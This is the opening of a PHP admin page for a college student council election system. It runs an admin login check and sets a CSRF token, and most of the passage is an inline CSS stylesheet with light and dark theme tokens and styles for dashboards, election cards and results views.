<?php
require_once __DIR__ . '/../includes/functions.php';
require_once __DIR__ . '/../config/db.php';

startSecureSession();
requireAdminLogin();

$csrfToken = csrfToken();
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Aklan Catholic College student council election administration panel.">
<link rel="icon" href="../assets/logo.png" type="image/png">
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Sora:wght@500;600;700;800&family=Inter:wght@400;500;600;700;800&family=IBM+Plex+Mono:wght@500;600&display=swap" rel="stylesheet">
<title>accvote | Election office</title>
<style>
:root{
    /* Tells the browser which UA color palette to use for NATIVE widget
       rendering (select dropdown popups, date-picker icons, number
       spinners, scrollbars, autofill). Without this, dark-theme text
       (white --ink) can be paired with a light system popup background
       → invisible white-on-white options. */
    color-scheme:light;
    --navy:#101828;
    --navy-2:#1d2939;
    --navy-3:#28374b;
    --lime:var(--brand-green-primary);
    --lime-dark:var(--brand-green-hover);
    --lime-soft:var(--accent-soft);
    /* Landing-page brand fonts carried inward (9.5 batch) */
    --font-display:'Sora',system-ui,sans-serif;
    --font-mono:'IBM Plex Mono',ui-monospace,monospace;
    --bg:#f5f7fb;
    --ink:#0f172a;
    --muted:#64748b;
    --line:#e7ebf1;
    --line-strong:#dbe1ea;
    --border-soft:#f1f5f9;
    --surface:#ffffff;
    --surface-2:#f8fafc;
    --surface-hover:#f1f5f9;
    --input-bg:#ffffff;
    --overlay:rgba(15,23,42,.5);
    --card-shadow:0 1px 2px rgba(15,23,42,.04), 0 10px 24px -14px rgba(15,23,42,.12);
    --card-shadow-hover:0 4px 10px rgba(15,23,42,.05), 0 18px 34px -16px rgba(15,23,42,.16);
    --radius-lg:18px;
    --radius-md:14px;
    --radius-sm:10px;
    --blue:#3b82f6;
    --purple:#8b5cf6;
    --amber:#f59e0b;
    --teal:#14b8a6;
    --danger:#dc2626;
    /* The admin panel inlines its own stylesheet and does NOT load
       assets/dashboard-app.css (that's the student dashboard). Results
       markup uses the student token names, which resolve to nothing here and
       silently fall back to the browser's initial values — invisible text on
       a dark card. These aliases map the shared names onto the admin panel's
       own tokens so both themes render correctly. */
    --text:var(--ink);
    --text-secondary:var(--muted);
    --border:var(--line);
    --border-strong:var(--line-strong);
    --card:var(--surface);
    --card-2:var(--surface-2);
    --accent:var(--lime);
    --accent-dark:var(--lime-dark);
    --warning:var(--amber);
}
/* ================= DARK THEME ================= */
/* Toggled via [data-theme="dark"] on <html> — see the theme switcher in
   the sidebar. Sidebar itself stays the same dark navy in both modes
   (it's already dark), so only the main content surface tokens change. */
[data-theme="dark"]{
    /* Native widgets (dropdown popups, pickers, spinners, scrollbars)
       must render with the dark UA palette to match the theme above. */
    color-scheme:dark;
    --bg:#0a1120;
    --ink:#e7ecf5;
    --muted:#8b98ad;
    --line:#232f45;
    --line-strong:#2c3a55;
    --border-soft:#1c2739;
    --surface:#111a2c;
    --surface-2:#0f1726;
    --surface-hover:#182238;
    --input-bg:#0f1726;
    --overlay:rgba(0,0,0,.65);
    --card-shadow:0 1px 2px rgba(0,0,0,.3), 0 10px 24px -14px rgba(0,0,0,.55);
    --card-shadow-hover:0 4px 12px rgba(0,0,0,.4), 0 18px 34px -16px rgba(0,0,0,.65);
    --danger:#f87171;
}

/* ================= RESULTS PANEL (Overview / Detail / Reports) =====
   These rules live here, not in assets/dashboard-app.css, because the admin
   panel inlines its own stylesheet and never loads that file (it belongs to
   the student dashboard). They were previously defined only in the student
   stylesheet, so every one of them resolved to nothing inside the admin panel
   — which is why the stat tiles rendered as unstyled stacked text and the
   report headings were invisible on the dark card.

   All colours go through the admin panel's own tokens (--surface, --ink,
   --muted, --line, --lime, --amber...), so both themes are handled by
   swapping the token values above rather than by duplicate dark-mode rules. */
.stat-strip{display:grid;grid-template-columns:repeat(auto-fit,minmax(210px,1fr));gap:1rem;margin-bottom:1.5rem;}
.stat-tile{
    background:var(--surface);border:1px solid var(--line);border-left:4px solid var(--line-strong);
    border-radius:10px;padding:.95rem 1.1rem 1rem;box-shadow:var(--card-shadow);
    display:flex;flex-direction:column;min-width:0;
}
/* The rail colour encodes meaning: lime = healthy, amber = needs attention,
   slate = nothing to act on yet. */
.stat-tile.tone-good{border-left-color:var(--lime-dark);}
.stat-tile.tone-warn{border-left-color:var(--amber);}
.stat-tile.tone-neutral{border-left-color:var(--line-strong);}
.stat-tile .k{font-size:.75rem;font-weight:700;text-transform:uppercase;letter-spacing:.06em;color:var(--muted);font-family:var(--font-mono);}
.stat-tile .v{font-size:1.9rem;font-weight:800;color:var(--ink);line-height:1.1;letter-spacing:-.02em;margin:.15rem 0 .2rem;font-family:var(--font-display);}
.stat-tile .s{font-size:.78rem;color:var(--muted);line-height:1.45;}
.stat-tile .hint{font-size:.72rem;color:var(--muted);margin-top:.5rem;padding-top:.5rem;border-top:1px dashed var(--line);line-height:1.45;}

/* Per-election summary — the "outside" view. */
.ov-table{width:100%;border-collapse:collapse;}
.ov-table th{text-align:left;font-size:.68rem;font-weight:700;text-transform:uppercase;letter-spacing:.06em;color:var(--muted);padding:0 .75rem .55rem;border-bottom:1px solid var(--line);white-space:nowrap;}
.ov-table td{padding:.7rem .75rem;border-bottom:1px solid var(--line);font-size:.86rem;color:var(--ink);vertical-align:middle;}
.ov-table tr:last-child td{border-bottom:none;}
.ov-table .num{text-align:right;font-variant-numeric:tabular-nums;white-space:nowrap;}
.ov-table .ov-name{font-weight:600;}
.ov-table .ov-sub{display:block;font-size:.74rem;color:var(--muted);margin-top:.15rem;}

/* Turnout meter — a fixed-width track so elections are comparable at a glance. */
.meter{display:flex;align-items:center;gap:.55rem;min-width:140px;}
.meter-track{flex:1;height:7px;min-width:64px;background:var(--surface-2);border-radius:999px;overflow:hidden;border:1px solid var(--line);}
.meter-fill{height:100%;background:var(--brand-green-accent);border-radius:999px;}
.meter-fill.low{background:var(--amber);}
.meter-fill.none{background:var(--line-strong);}
.meter-label{font-size:.8rem;font-weight:700;color:var(--ink);font-variant-numeric:tabular-nums;min-width:46px;text-align:right;}

/* "Needs your attention" */
.ov-flags{display:flex;flex-direction:column;gap:.55rem;}
.ov-flag{display:flex;align-items:flex-start;gap:.6rem;padding:.65rem .85rem;border-radius:8px;background:var(--surface-2);border:1px solid var(--line);border-left-width:3px;font-size:.85rem;line-height:1.5;color:var(--ink);}
.ov-flag .flag-icon{flex-shrink:0;line-height:1.4;}
.ov-flag.warn{border-left-color:var(--amber);}
.ov-flag.info{border-left-color:var(--line-strong);}
.ov-flag.good{border-left-color:var(--lime-dark);}

/* Chart containers */
.chart-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(340px,1fr));gap:1.25rem;}
.chart-grid .span-full{grid-column:1 / -1;}
.chart-card{background:var(--surface);border:1px solid var(--border);border-radius:12px;padding:1.1rem 1.25rem 1.25rem;box-shadow:var(--card-shadow);display:flex;flex-direction:column;min-width:0;}
.chart-card-head{display:flex;align-items:baseline;justify-content:space-between;gap:.75rem;margin-bottom:.2rem;flex-wrap:wrap;}
.chart-card-title{font-size:.95rem;font-weight:800;color:var(--ink);margin:0;}
.chart-card-sub{font-size:.76rem;color:var(--muted);margin:0 0 .9rem;line-height:1.5;}
.chart-box{position:relative;height:260px;min-width:0;}
.chart-box.tall{height:340px;}
.chart-empty{display:flex;align-items:center;justify-content:center;height:100%;min-height:120px;text-align:center;color:var(--muted);font-size:.85rem;padding:1rem;}
/* Lives OUTSIDE .chart-box on purpose: the box has a fixed height, so
   anything inserted after the canvas would overflow the card. */
.chart-legend-note{font-size:.72rem;color:var(--muted);margin:.75rem 0 0;line-height:1.5;}
.chip-legend{display:flex;flex-wrap:wrap;gap:.4rem;margin-top:.8rem;}
.chip-legend .chip{display:inline-flex;align-items:center;gap:.35rem;font-size:.74rem;color:var(--muted);background:var(--surface-2);border:1px solid var(--line);padding:.22rem .55rem;border-radius:999px;}
.chip-legend .swatch{width:10px;height:10px;border-radius:3px;flex-shrink:0;}

/* Report preview rows — the heading previously used var(--navy) via inline
   styles; it now comes from the token set above. */
/* Reports preview. The section heading previously carried an inline
   color:var(--navy). --navy is #101828 — near-black — so on the dark card in
   dark mode the election name (e.g. "Engineering — Department Student
   Government") was invisible. Colour now comes from a token that is
   redefined per theme, stated explicitly rather than left to inheritance. */
.report-preview h4{margin:0 0 .5rem;font-size:.95rem;color:var(--ink);border-bottom:1px solid var(--line);padding-bottom:.45rem;}
.report-row{display:flex;justify-content:space-between;gap:1rem;padding:.6rem 0;border-bottom:1px solid var(--border);}
.report-row:last-child{border-bottom:none;}
.report-row .pos{font-weight:600;color:var(--ink);}
.report-row .who{text-align:right;color:var(--ink);}
.report-row .who-none{color:var(--muted);font-style:italic;}
/* "Reports & Export" lives outside the pill group, right-aligned; a darker
   shade marks it active while its view is open. */
.reports-btn-active{background:var(--brand-green-primary);border-color:var(--brand-green-primary);color:var(--on-accent);}
.report-section-row{display:flex;align-items:center;gap:.6rem;padding:.5rem .65rem;border:1px solid var(--line);border-radius:8px;margin-bottom:.45rem;background:var(--input-bg);font-size:.88rem;}
.report-section-row input[type="checkbox"]{width:16px;height:16px;flex:0 0 auto;}

*{box-sizing:border-box;}
body{margin:0;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',system-ui,Roboto,sans-serif;background:var(--bg);color:var(--ink);-webkit-font-smoothing:antialiased;}

/* ================= SHELL / SIDEBAR ================= */
#appShell{display:flex;min-height:100vh;}
.sidebar{
    width:248px;background:linear-gradient(180deg,var(--navy) 0%,#0b1220 100%);color:#cbd5e1;display:flex;flex-direction:column;
    position:fixed;top:0;left:0;bottom:0;z-index:1000;transition:transform .3s ease;overflow:hidden;
}
.sidebar .logo-area{padding:1.75rem 1.5rem 1.25rem;text-align:center;flex-shrink:0;}
.sidebar .logo-area .badge img{max-width:84px;height:auto;filter:drop-shadow(0 4px 10px rgba(0,0,0,.3));}
.sidebar .logo-area h2{color:#fff;margin:.75rem 0 0;font-weight:600;font-size:1rem;letter-spacing:-.01em;}
.sidebar .logo-area .tag{color:#64748b;font-size:.68rem;letter-spacing:.08em;text-transform:uppercase;margin-top:.15rem;}
.sidebar nav{flex:1;overflow-y:auto;padding:.75rem .75rem;}
.sidebar nav a{
    display:flex;align-items:center;gap:.75rem;padding:.65rem .85rem;margin-bottom:.15rem;color:#94a3b8;text-decoration:none;
    border-radius:10px;transition:background .15s,color .15s;cursor:pointer;font-size:.88rem;font-weight:500;
}
.sidebar nav a .ic,.sidebar nav a .nav-icon{width:18px;height:18px;flex-shrink:0;display:inline-flex;align-items:center;justify-content:center;}
.nav-icon svg{width:100%;height:100%;}
.logout-link .nav-icon{width:18px;height:18px;flex-shrink:0;display:inline-flex;}
.logout-link .nav-icon svg{width:100%;height:100%;}
.sidebar nav a:hover{background:rgba(255,255,255,.06);color:#e2e8f0;}
.sidebar nav a.active{background:var(--lime);color:#052e16;font-weight:700;}
.sidebar nav a.active .nav-icon{color:#052e16;}
.sidebar nav a.disabled{opacity:.4;cursor:not-allowed;}
.sidebar nav a.disabled:hover{background:transparent;color:#94a3b8;}
.sidebar .logout-link{padding:.5rem .75rem .75rem;border-top:1px solid rgba(255,255,255,.08);flex-shrink:0;background:transparent;}
.sidebar .logout-link a{display:flex;align-items:center;gap:.75rem;padding:.65rem .85rem;color:#f87171;text-decoration:none;cursor:pointer;font-size:.88rem;font-weight:500;border-radius:10px;transition:background .15s;}
.sidebar .logout-link a:hover{background:rgba(248,113,113,.12);text-decoration:none;}
.sidebar .logout-link a .nav-icon{width:18px;height:18px;}

.main-content{margin-left:248px;flex:1;padding:2rem 2.25rem;transition:margin-left .3s;min-width:0;}
.page-header{
    display:flex;justify-content:space-between;align-items:center;margin-bottom:1.75rem;padding-bottom:1.1rem;
    border-bottom:1px solid var(--line);flex-wrap:wrap;gap:.5rem;position:sticky;top:0;background:var(--bg);
    z-index:500;padding-top:.25rem;
}
.page-header h1{margin:0;font-weight:700;color:var(--ink);font-size:1.5rem;letter-spacing:-.01em;}
.page-header .date{font-size:.85rem;color:var(--muted);}
.hamburger{display:none;background:none;border:none;font-size:1.8rem;color:var(--ink);cursor:pointer;padding:.25rem .5rem;line-height:1;}
.sidebar-overlay{display:none;position:fixed;inset:0;background:rgba(0,0,0,.4);z-index:999;opacity:0;transition:opacity .3s;}
.sidebar-overlay.active{display:block;opacity:1;}

.panel{display:none;}
.panel.active{display:block;}

/* ================= SHARED COMPONENTS ================= */
.stats-bar{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:1rem;margin-bottom:2rem;}
.stat-box{background:var(--surface);border-radius:var(--radius-md);padding:1.1rem 1.25rem;box-shadow:var(--card-shadow);border:1px solid var(--line);display:flex;flex-direction:column;gap:.6rem;text-align:left;}
.stat-box .stat-icon{width:34px;height:34px;border-radius:9px;display:flex;align-items:center;justify-content:center;flex-shrink:0;}
.stat-box .stat-icon svg{width:18px;height:18px;}
.stat-box .stat-number{font-size:1.85rem;font-weight:800;color:var(--ink);letter-spacing:-.02em;line-height:1;}
.stat-box .stat-label{font-size:.8rem;color:var(--muted);font-weight:500;}
.section-title{font-size:1.15rem;font-weight:700;color:var(--ink);margin:0 0 1rem;letter-spacing:-.01em;font-family:var(--font-display);}
.card{background:var(--surface);border-radius:var(--radius-md);box-shadow:var(--card-shadow);border:1px solid var(--line);padding:1.5rem;}
.grid-2{display:grid;grid-template-columns:1.3fr 1fr;gap:1.25rem;}
@media (max-width:1000px){.grid-2{grid-template-columns:1fr;}}
.muted{color:var(--muted);}
.btn{
    box-sizing:border-box;height:42px;display:inline-flex;align-items:center;justify-content:center;gap:.4rem;
    border-radius:10px;font-weight:600;font-size:.85rem;font-family:inherit;padding:0 1.1rem;
    transition:background .15s,border-color .15s,transform .1s,box-shadow .15s;border:1.5px solid transparent;
    text-decoration:none;cursor:pointer;white-space:nowrap;
}
.btn:active{transform:scale(.98);}
.btn-primary{background:var(--brand-green-primary);color:var(--on-accent);border-color:var(--brand-green-primary);box-shadow:none;}
.btn-primary:hover{background:var(--brand-green-hover);border-color:var(--brand-green-hover);color:var(--on-accent);}
.btn-primary:disabled{opacity:.5;cursor:not-allowed;box-shadow:none;}
.btn-secondary{background:var(--surface);color:var(--ink);border-color:var(--line-strong);}
.btn-secondary:hover{background:var(--surface-hover);border-color:#94a3b8;}
.btn-danger{background:var(--surface);color:#dc2626;border-color:#fecaca;}
.btn-spinner{display:inline-block;width:14px;height:14px;border-radius:50%;border:2px solid rgba(255,255,255,.4);border-top-color:#fff;animation:btnSpin .7s linear infinite;flex-shrink:0;margin-right:.4rem;vertical-align:-2px;}
.btn-spinner.dark{border-color:rgba(15,23,42,.25);border-top-color:var(--ink);}
@keyframes btnSpin{to{transform:rotate(360deg);}}
.btn-danger:hover{background:rgba(220,38,38,.1);border-color:#f87171;}
.btn-navy{background:var(--navy);color:#fff;border-color:var(--navy);}
.btn-navy:hover{background:var(--navy-2);}
.btn-sm{height:34px;font-size:.78rem;padding:0 .8rem;}
.btn-block{width:100%;}
.pill-toggle{display:flex;gap:.5rem;flex-wrap:wrap;}
.pill-toggle button{
    border:1.5px solid var(--line-strong);background:var(--surface);color:var(--muted);padding:.4rem .85rem;border-radius:999px;
    font-size:.78rem;font-weight:600;cursor:pointer;transition:.15s;
}
.pill-toggle button.selected{background:var(--navy);color:#fff;border-color:var(--navy);}
/* Segmented view switch - for pairs that SWITCH THE VIEW of the same
   content (Results: Overview / Election Detail), unlike pill-toggle's
   loose pills which read as sort/filter actions (Elections statuses). */
.view-switch{display:inline-flex;gap:.2rem;background:var(--surface-2);border:1px solid var(--line);border-radius:10px;padding:.22rem;}
.view-switch button{
    border:1px solid transparent;background:transparent;color:var(--muted);padding:.42rem 1.1rem;border-radius:8px;
    font-size:.78rem;font-weight:600;cursor:pointer;transition:.15s;white-space:nowrap;
}
.view-switch button:hover{color:var(--ink);}
.view-switch button.selected{background:var(--brand-green-primary);color:var(--on-accent);box-shadow:none;}
[data-theme="dark"] .view-switch button.selected{background:var(--brand-green-primary);color:var(--on-accent);box-shadow:none;border:1px solid var(--brand-green-primary);}
.alert{padding:.9rem 1rem;border-radius:var(--radius-sm);margin-bottom:1rem;font-size:.9rem;display:flex;align-items:flex-start;gap:.6rem;}
.alert-success{background:#ecfdf3;color:#065f46;border:1px solid #d1fae5;}
.alert-error{background:#fef2f2;color:#991b1b;border:1px solid #fee2e2;}
.alert-info{background:#eff6ff;color:#1e40af;border:1px solid #dbeafe;}
.alert-warning{background:#fffbeb;color:#92400e;border:1px solid #fde68a;}
.progress-bar-track{background:#eef1f6;border-radius:20px;height:8px;overflow:hidden;margin-top:.3rem;}
.progress-bar-fill{background:var(--brand-green-accent);height:100%;border-radius:20px;transition:width .4s ease;}

.status-large{display:inline-flex;align-items:center;gap:.5rem;font-size:.75rem;font-weight:700;letter-spacing:.04em;text-transform:uppercase;color:var(--success);background:var(--success-soft);padding:.4rem .85rem .4rem .7rem;border-radius:999px;line-height:1;}
.status-large .status-dot{width:8px;height:8px;border-radius:50%;background:var(--success);flex-shrink:0;}
.status-large.closed{color:#b91c1c;background:rgba(239,68,68,.1);}
.status-large.closed .status-dot{background:#ef4444;}
.status-large.paused{color:#92400e;background:rgba(245,158,11,.15);}
.status-large.paused .status-dot{background:#f59e0b;}
.status-large.scheduled{color:#3730a3;background:rgba(99,102,241,.12);}
.status-large.scheduled .status-dot{background:#6366f1;}
.status-large.draft{color:#475569;background:rgba(100,116,139,.14);}
.status-large.draft .status-dot{background:#64748b;}

/* ================= DASHBOARD PANEL ================= */
.dept-row{display:flex;align-items:center;gap:1rem;padding:.7rem 0;border-bottom:1px solid var(--border-soft);}
.dept-row:last-child{border-bottom:none;}
.dept-row .dept-name{width:70px;flex-shrink:0;font-weight:600;font-size:.85rem;}
.dept-row .dept-bar{flex:1;}
.dept-row .dept-nums{width:150px;flex-shrink:0;text-align:right;font-size:.78rem;color:var(--muted);}
.donut-wrap{display:flex;align-items:center;justify-content:center;gap:1.5rem;flex-wrap:wrap;}
.donut-legend{display:flex;flex-direction:column;gap:.5rem;font-size:.85rem;}
.donut-legend .lg-item{display:flex;align-items:center;gap:.5rem;}
.donut-legend .dot{width:10px;height:10px;border-radius:50%;flex-shrink:0;}
.insight-list{margin:0;padding-left:1.1rem;font-size:.87rem;color:var(--ink);line-height:1.7;}

.log-item{display:flex;gap:.75rem;padding:.6rem 0;border-bottom:1px solid var(--border-soft);font-size:.85rem;}
.log-item:last-child{border-bottom:none;}
.log-item .log-time{color:var(--muted);white-space:nowrap;font-variant-numeric:tabular-nums;flex-shrink:0;}
.log-item .log-text{color:var(--ink);}
.panel-flex-header{display:flex;justify-content:space-between;align-items:center;margin-bottom:1rem;}

.rm-head{display:flex;justify-content:space-between;align-items:flex-start;flex-wrap:wrap;gap:.75rem;margin-bottom:.5rem;}
.results-mini{border-bottom:1px solid var(--border-soft);padding-bottom:1rem;margin-bottom:1rem;}
.results-mini:last-child{border-bottom:none;margin-bottom:0;padding-bottom:0;}
.results-mini .rm-title{font-weight:600;font-size:.92rem;}
.results-block .rm-head .btn{flex-shrink:0;}

/* ================= ELECTION PANEL — CARDS ================= */
.election-cards{display:flex;flex-direction:column;gap:1.25rem;}
.election-card{background:var(--surface);border-radius:var(--radius-lg);border:1px solid var(--line);box-shadow:var(--card-shadow);padding:1.6rem 1.75rem;border-top:3px solid var(--lime);display:flex;flex-direction:column;gap:1rem;transition:box-shadow .2s;}
.election-card:hover{box-shadow:var(--card-shadow-hover);}
/* Left-edge accent color echoes the status badge, so a card reads its
   status at a glance even before you get to the badge text — and ties
   visually back to its group header below. */
.election-card.status-ongoing{border-top-color:var(--success);}
.election-card.status-paused{border-top-color:#f59e0b;}
.election-card.status-scheduled{border-top-color:#6366f1;}
.election-card.status-draft{border-top-color:#94a3b8;}
.election-card.status-closed{border-top-color:#ef4444;}

/* Status group headers — elections are grouped (Ongoing / Paused /
   Upcoming / Drafts / Ended) instead of listed in raw, unordered API
   order, so a mixed list doesn't read as random clutter. */
.election-group-header{display:flex;align-items:center;gap:.55rem;margin:1.9rem 0 .85rem;}
.election-group-header:first-of-type{margin-top:.25rem;}
.election-group-header .dot{width:9px;height:9px;border-radius:50%;flex-shrink:0;}
.election-group-header .dot.ongoing{background:var(--success);}
.election-group-header .dot.paused{background:#f59e0b;}
.election-group-header .dot.scheduled{background:#6366f1;}
.election-group-header .dot.draft{background:#94a3b8;}
.election-group-header .dot.closed{background:#ef4444;}
.election-group-header .label{font-size:.78rem;font-weight:700;text-transform:uppercase;letter-spacing:.05em;color:var(--muted);}
.election-group-header .count{background:var(--surface-2);color:var(--muted);padding:.1rem .55rem;border-radius:999px;font-size:.72rem;font-weight:700;}
.election-group-header::after{content:'';flex:1;height:1px;background:var(--line);}

/* Status filter pills at the top of Election Management */
.election-filter-bar{display:flex;flex-wrap:wrap;gap:.5rem;margin-bottom:1.5rem;}
.election-filter-bar button{
    border:1.5px solid var(--line-strong);background:var(--surface);color:var(--muted);padding:.45rem .95rem;border-radius:999px;
    font-size:.8rem;font-weight:600;cursor:pointer;transition:.15s;display:inline-flex;align-items:center;gap:.4rem;
}
.election-filter-bar button .dot{width:7px;height:7px;border-radius:50%;flex-shrink:0;}
.election-filter-bar button.selected{background:var(--navy);color:#fff;border-color:var(--navy);}
.election-filter-bar button .fbadge{background:rgba(15,23,42,.06);padding:.05rem .4rem;border-radius:999px;font-size:.7rem;}
.election-filter-bar button.selected .fbadge{background:rgba(255,255,255,.18);}

/* ================= ELECTION LOGOS (SSG site logo + per-department DSG) ================= */
/* Same badge treatment everywhere an election's type/department needs a
   visual identity: an image if one's been uploaded, else the generic
   placeholder glyph (see defaultElectionLogoSvg() in includes/functions.php
   / ELOGO_PLACEHOLDER_SVG below), which uses currentColor so it reads
   correctly in both light and dark mode without a separate asset. */
.election-logo-badge{
    width:44px;height:44px;padding:0;border-radius:50%;background:var(--surface-2);border:1px solid var(--line);
    display:flex;align-items:center;justify-content:center;flex-shrink:0;overflow:hidden;
}
.election-logo-badge .elogo-img{display:block;width:100%;height:100%;padding:0;border-radius:50%;object-fit:cover;background:transparent;}
.election-logo-badge .elogo-placeholder{width:55%;height:55%;color:var(--muted);}
.logo-upload-row{display:flex;align-items:center;gap:1rem;flex-wrap:wrap;}
.logo-upload-row .election-logo-badge{width:64px;height:64px;}
.settings-row .election-logo-badge{width:38px;height:38px;}

.card-top-row{display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:.6rem;}
.remaining-time{display:inline-flex;align-items:baseline;gap:.4rem;font-size:.82rem;color:var(--muted);background:var(--surface-2);padding:.4rem .8rem;border-radius:999px;white-space:nowrap;}
.remaining-time strong{color:var(--ink);font-weight:600;font-size:.78rem;}
.remaining-time span{color:var(--ink);font-weight:700;font-variant-numeric:tabular-nums;}
.election-title{font-size:1.3rem;font-weight:700;color:var(--ink);margin:0;}
.election-sub{font-size:.82rem;color:var(--muted);margin-top:0.2rem;}
.sy-badge{display:inline-flex;align-items:center;gap:.35rem;font-size:.72rem;font-weight:700;color:#92400e;background:#fef3c7;padding:.3rem .7rem;border-radius:999px;white-space:nowrap;}
[data-theme="dark"] .sy-badge{color:#fbbf24;background:rgba(245,158,11,.16);}
.schedule-box{background:var(--surface-2);border-radius:12px;padding:1rem 1.1rem;display:flex;flex-wrap:wrap;gap:1rem;align-items:flex-end;}
.schedule-field{display:flex;flex-direction:column;gap:.3rem;}
.schedule-field label{font-size:.72rem;font-weight:700;text-transform:uppercase;letter-spacing:.03em;color:var(--muted);}
.schedule-field input{padding:.45rem .6rem;border:1px solid var(--line);border-radius:8px;font-size:.85rem;background:var(--input-bg);color:var(--ink);}
.schedule-field input:disabled{background:var(--surface-2);color:var(--muted);}
.card-actions{display:flex;flex-wrap:wrap;gap:.6rem;align-items:center;}
.card-actions .btn{flex:0 0 auto;}
.action-group-primary{display:flex;flex-wrap:wrap;gap:.6rem;flex:1 1 auto;}
.action-group-secondary{display:flex;flex-wrap:wrap;gap:.6rem;margin-left:auto;}
.turnout-line{font-size:.82rem;color:var(--muted);}

/* ================= CREATE ELECTION WIZARD ================= */
.wizard-topbar{display:flex;align-items:center;gap:1rem;margin-bottom:1.5rem;}
.wizard-topbar .back-btn{background:none;border:none;color:var(--ink);font-weight:600;cursor:pointer;display:flex;align-items:center;gap:.3rem;font-size:.9rem;padding:.3rem 0;}
.wizard-topbar .back-btn:hover{color:var(--lime-dark);}
.type-choice-row{display:grid;grid-template-columns:1fr 1fr;gap:1.25rem;margin-bottom:1.5rem;}
@media (max-width:700px){.type-choice-row{grid-template-columns:1fr;}}
.type-choice{
    border:2px solid var(--line);border-radius:16px;padding:1.5rem;text-align:center;cursor:pointer;background:var(--surface);
    transition:.15s;
}
.type-choice:hover{border-color:#bbf7d0;}
.type-choice.selected{border-color:var(--brand-green-primary);background:var(--accent-soft);}
.type-choice .tc-icon{font-size:2rem;margin-bottom:.5rem;}
.type-choice h3{margin:.2rem 0;color:var(--ink);}
.type-choice p{color:var(--muted);font-size:.85rem;margin:0;}

.wizard-section{background:var(--surface);border-radius:var(--radius-md);box-shadow:var(--card-shadow);border:1px solid var(--line);padding:1.5rem;margin-bottom:1.25rem;}
.wizard-section h3{margin:0 0 1rem;font-size:1.05rem;color:var(--ink);}
.form-row{display:flex;flex-direction:column;gap:.35rem;margin-bottom:1rem;}
.form-row label{font-size:.82rem;font-weight:600;color:var(--ink);}
.form-row input[type=text], .form-row input[type=number], .form-row input[type=password], .form-row select, .form-row textarea{
    padding:.6rem .75rem;border:1px solid var(--line);border-radius:8px;font-size:.88rem;font-family:inherit;background:var(--input-bg);color:var(--ink);
}
.form-row textarea{resize:vertical;min-height:70px;}
.two-col{display:grid;grid-template-columns:1fr 1fr;gap:1rem;}
@media (max-width:640px){.two-col{grid-template-columns:1fr;}}

.toggle-switch{display:inline-flex;align-items:center;gap:.6rem;cursor:pointer;user-select:none;}
.toggle-switch .track{width:42px;height:24px;border-radius:999px;background:#cbd5e1;position:relative;transition:.2s;flex-shrink:0;}
.toggle-switch .track::after{content:'';position:absolute;top:3px;left:3px;width:18px;height:18px;border-radius:50%;background:#fff;transition:.2s;}
.toggle-switch.on .track{background:var(--brand-green-primary);}
.toggle-switch.on .track::after{left:21px;}

.party-input-list{display:flex;flex-direction:column;gap:.6rem;margin-top:.75rem;}
.party-input-list input{padding:.55rem .7rem;border:1px solid var(--line);border-radius:8px;font-size:.85rem;background:var(--input-bg);color:var(--ink);}

table.pos-table{width:100%;border-collapse:collapse;margin-top:1rem;font-size:.85rem;}
table.pos-table th{text-align:left;color:var(--muted);font-size:.72rem;text-transform:uppercase;letter-spacing:.03em;padding:.5rem .4rem;border-bottom:2px solid var(--line);}
table.pos-table td{padding:.5rem .4rem;border-bottom:1px solid var(--border-soft);vertical-align:middle;}
table.pos-table input, table.pos-table select{width:100%;padding:.4rem .5rem;border:1px solid var(--line);border-radius:6px;font-size:.83rem;background:var(--input-bg);color:var(--ink);}

.candidate-block{border:1px solid var(--line);border-radius:14px;padding:1.1rem 1.25rem;margin-bottom:1rem;background:var(--surface-2);}
.candidate-block h4{margin:0 0 .8rem;font-size:.95rem;color:var(--ink);}
.candidate-photo-row{display:flex;gap:1rem;align-items:center;margin-bottom:.9rem;}
.candidate-photo-row img{width:64px;height:64px;border-radius:50%;object-fit:cover;background:#e2e8f0;border:2px solid #fff;box-shadow:0 1px 4px rgba(0,0,0,.1);}
.position-group-title{font-weight:700;color:var(--navy);margin:1.5rem 0 .75rem;font-size:1rem;}
.position-group-title:first-child{margin-top:0;}

.wizard-footer{display:flex;justify-content:space-between;gap:1rem;margin-top:1.5rem;}

/* ================= RESULTS PANEL ================= */
.results-visibility-row{display:flex;flex-wrap:wrap;gap:.5rem;align-items:center;margin-bottom:.75rem;}
.results-visibility-row .vis-label{font-size:.78rem;color:var(--muted);font-weight:600;margin-right:.3rem;}
.result-row{margin-bottom:.9rem;}
.result-header{display:flex;justify-content:space-between;font-size:.88rem;}
.results-block{margin-bottom:1.75rem;}

/* ================= LOGS PANEL ================= */
.logs-full{background:var(--surface);border-radius:var(--radius-md);box-shadow:var(--card-shadow);border:1px solid var(--line);overflow:hidden;}
.logs-full .log-item{padding:.85rem 1.5rem;}
.logs-filter{display:flex;gap:.5rem;margin-bottom:1rem;flex-wrap:wrap;}
.log-day-header{padding:.7rem 1.5rem;font-size:.72rem;font-weight:700;text-transform:uppercase;letter-spacing:.05em;color:var(--muted);background:var(--surface-2);border-bottom:1px solid var(--line);}
/* Batch A3: throttle card in the Logs view */
.throttle-card{margin:0 0 1rem;padding:1rem 1.25rem;border:1px solid var(--line);border-radius:12px;background:var(--surface-2)}
.throttle-head h3{margin:0 0 .15rem;font-size:.95rem}
.throttle-head p{margin:0 0 .75rem;font-size:.78rem;color:var(--muted)}
.throttle-row{display:flex;align-items:center;gap:.75rem;padding:.5rem 0;border-top:1px solid var(--line)}
.throttle-row:first-of-type{border-top:none}
.throttle-info{display:flex;flex-direction:column;gap:.1rem;min-width:0;flex:1}
.throttle-info strong{font-size:.82rem}
.throttle-id{font-family:var(--font-mono);font-size:.72rem;color:var(--muted);overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.throttle-count{font-size:.75rem;color:var(--muted);white-space:nowrap}
/* Batch B1: admin accounts card */
.adminacct-row{display:flex;align-items:center;gap:.75rem;padding:.6rem 0;border-top:1px solid var(--line)}
.adminacct-row:first-of-type{border-top:none}
.adminacct-info{display:flex;flex-direction:column;gap:.1rem;flex:1;min-width:0}
.adminacct-info strong{font-size:.85rem}
